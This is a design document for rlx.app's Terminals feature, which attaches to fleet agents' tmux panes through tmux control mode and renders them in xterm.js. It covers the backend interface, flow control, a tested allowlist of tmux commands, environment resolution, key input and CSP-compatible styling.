Developer › Terminals shows a fleet agent's real tmux pane and drives it: the pane's current screen in its colours, its live output, and every key typed. The web side is src/terminal/ (xterm.js 6 with WebGL and Unicode 11 widths); the core side is src-tauri/src/terminal/.

**One interface, two hosts.** The UI talks to a `TerminalBackend`, with these operations:
- list panes;
- open (the current screen, then the live stream);
- write (text, raw bytes, a named key, or a paste);
- resize;
- ack;
- close.

`TmuxBackend` is the only one today. `RlxdBackend` comes later: see the `// rlxd later` comment in backend.rs. It connects with hello `{role: "tui", client: "rlx.app"}` and the home's `rlxd/token`; that role may call every PTY method. It maps:
- open → `pty.subscribe {read_only: false}` (its snapshot arrives as a Screen, its output as Output, `exited` as Ended);
- write → `pty.write`;
- resize → `pty.resize`;
- close → drops the subscription.

The backend is chosen per agent. `fleet ls` will add `host` (`tmux` | `rlxd`); a row without one is tmux's.

**Transport: tmux control mode, one client per session.** The client runs:

```
tmux -u -N -S <socket> -C attach-session -E -t <session> -f ignore-size,no-output,pause-after=5
```

It reads `%output` (the pane's own bytes, exactly as the program wrote them) and writes xterm.js from them. The first screen comes from one chained command:
1. `list-panes` with the pane's facts: size, cursor, alternate screen, scroll region, and the wrap, insert, keypad and mouse modes;
2. `capture-pane -e -N -S -2000`: the history and the screen, with their colours;
3. `capture-pane -a`: the saved main screen, when a program is on the alternate screen.

These are turned into one escape sequence that rebuilds the screen, the scroll region, the modes and the cursor. Weighed:

| Option | Fidelity | Latency | Idle CPU, ~15 panes | Effect on other clients |
|---|---|---|---|---|
| **Control mode (chosen)** | The pane's exact bytes, plus a capture for the first screen | Pushed as written | None while idle: a blocked read; panes no view shows are paused | None: `ignore-size` keeps it out of window sizing; it selects nothing |
| Polling `capture-pane` | Snapshots only: fast output between polls is lost, the cursor and modes are guessed | The poll interval | Constant: a tmux call per pane per tick | None |
| `pipe-pane` | Raw bytes but no first screen | Pushed | Low | Takes the pane's only pipe, which rlx or the user may hold |
| A normal client in a PTY | tmux's own rendering, status bar included | Pushed | Low | Sizes windows to the app's view and changes the session's current window |
| A grouped session (`new-session -t`) | As a normal client | Pushed | Low | Creates a session, which rlx.app never does |

**Idle CPU and flow control.** Nothing polls.
- Panes no view shows are paused for this client (`refresh-client -A '%N:pause'`), so tmux sends nothing for them. They are never set to `off`, which can stop a pane's output when every attached client is a control client.
- The first view turns `no-output` off.
- `pause-after=5` pauses a pane this client falls 5 s behind on; the app then catches up by redrawing it.
- xterm.js acknowledges what it has written. A view more than 4 MiB behind stops receiving and is redrawn once caught up.
- The reader thread never waits on the webview.
- WebGL draws only the shown view. Hidden views keep their stream and buffer but draw nothing (WebKit caps live WebGL contexts).

**Stability rules, and what holds each.**
1. *rlx.app never starts a tmux server, and never ends a process.*
   - Every tmux call carries `-N`, which never starts a server.
   - Every command passes the allowlist in allowlist.rs, the one place tmux commands are named. Allowed: `attach-session`, `list-sessions`, `list-panes`, `capture-pane`, `send-keys`, `set-buffer`, `paste-buffer`, `delete-buffer`, `refresh-client` and `resize-window`, with per-command flag checks (for example, `refresh-client -A` takes only `pause` and `continue`, and buffers must be the app's own `rlxapp-paste-*`).
   - Tests fail if the list changes without review, if a destructive command (`kill-*`, `respawn-*`, `run-shell`, `detach-client` and the rest) joins it, or if any product source outside the allowlist names one.
   - With no server, the screen says "No rlx fleet is running" and does nothing else. Agent lifecycle is `rlx fleet …`'s, in a later task.
2. *Quitting, crashing or force-quitting the app leaves every server and pane as it was.* The app's only presence on a server is its control clients. They are its child processes, reading its pipe: however the app ends, the pipe closes and tmux drops that client. `-E` keeps the client from touching the session's environment.
   - Tests on a private server check that the server, every pane and every pane's process survive a closed view, a clean exit and SIGKILL of a process holding views, and that no client is left.
   - scripts/mac-terminal-check.sh checks the same on the real app.
3. *An agent's window is never sized for the app's view.* `ignore-size` clients don't count in window sizing. The view instead fits its font (7 to 13 px) to the pane's columns and rows.
   - A pane too big for the box even at 7 px scrolls inside the box. It is never cut, and the page never overflows.
   - The only resize is the user's: the view's ⋯ menu → **Fit the agent's window to this view** sends `resize-window -x -y`. That sets the window's `window-size` to `manual`, as rlx's TUI does when it forwards its own size.
   - The next resize from rlx's TUI or a terminal sizes the window again.
4. *One allowlist, tested*, as in rule 1.
5. *Tests never touch the fleet.* They use `tmux -L rlxapp-test-<random> -f /dev/null` with dummy programs, and kill only that server. No test reads `~/.rlx`. CI installs tmux on macOS and Linux and makes these tests required there (`RLXAPP_REQUIRE_TMUX=1`).

**Finding agents.**
- Projects come from `rlx --json project list` (the ones with a fleet codename). Then `rlx --json fleet ls --all --project <codename>` runs for each, in parallel, capped at 15 s.
- Only when rlx can't list its projects are they read from the fleet server's `asq-<codename>` session names.
- Each agent's pane is opened on the socket rlx recorded for it: `socket_at`, then `agent.socket_path`, then `-L agent.tmux_socket`. The pane is `agent.pane_id`. The `-L asq` path is never computed.
- Ended and held rows have no pane to open. Panes no agent claims are listed by their window name.
- `RLXAPP_TMUX_SOCKET=<name or path>` shows that server instead and doesn't ask rlx. It is for screenshots and checks on a private server.

**Environment.** A Finder-launched app inherits launchd's environment, not the shell's.
- On first use the app asks the login shell once, non-interactively, with a 5 s cap: `$SHELL -l -c '/usr/bin/env -0'`, with `RLXAPP_RESOLVING_ENVIRONMENT=1` set.
- It keeps `PATH`, `RLX_HOME`, `AISQUARE_HOME`, `TMUX_TMPDIR`, `LANG` and `LC_*`.
- The shell is non-interactive because `~/.zshrc` often starts or attaches tmux, prints, or prompts. The trade-off: a variable exported only in `~/.zshrc` (`RLX_HOME`, say) isn't seen. Set it in `~/.zprofile` or `~/.zshenv`.
- Missing tools are then looked for in `~/.local/bin`, `/opt/homebrew/bin`, `/usr/local/bin`, `/opt/local/bin` and `/usr/bin`. If tmux or rlx is still missing, the screen says so ("tmux not found", "rlx not found") and does nothing else.
- `TMUX` and `TMUX_PANE` are removed from every child, so an app started from inside tmux behaves the same.

**Keys and input.** While a terminal has focus, every key goes to the agent except F12, which hands focus back to the app (Enter or a click returns it).
- Named keys go by their tmux names (`send-keys -t %3 C-c`), so tmux encodes them for the pane's modes.
- Text and raw bytes go as hex (`send-keys -H`), in 256-byte chunks.
- A paste goes through the app's own buffer (`set-buffer -b rlxapp-paste-…`, then `paste-buffer -p -d`), so a program that asked for bracketed paste gets it.
- ⌘ shortcuts stay the app's, as in any macOS terminal.
- Queries a program sends to its terminal (device attributes, cursor reports, colours) are answered by tmux. xterm.js's own answers are dropped, or the agent would read them as typing.

**Look.** Colours come from the theme tokens (xtermTheme.ts): background, foreground, cursor, selection, and the 16 ANSI colours from the status and accent tokens. The main window's CSP (`style-src 'self'`) blocks the `<style>` elements xterm.js adds and the `style` attributes its DOM renderer sets (24-bit colours), so cspStyles.ts applies both through CSSOM: `<style>`s become constructed stylesheets, and a blocked attribute becomes the element's `style.cssText`. CSSOM isn't governed by CSP, so the CSP stays as it is. WebGL draws the shown view; xterm.js's DOM renderer draws when WebGL is unavailable or lost, and scripts/mac-terminal-check.sh shoots both.

**Windows.** The tmux backend reports "Terminals need tmux, which is unavailable on Windows."; its tests are skipped there, and it compiles. On Windows, terminals come with rlxd's ConPTY host.

**Measured.** scripts/mac-terminal-check.sh runs the real app on a private server with ten stand-in agents. It reports:
- idle CPU and memory with 0, 1 and 10 views;
- keystroke latency;
- window-only screenshots in both themes;
- the quit check.

The test build has the cargo feature `terminal-drive` (src-tauri/src/terminal/drive.rs). It lets the script drive the UI; releases never enable it.
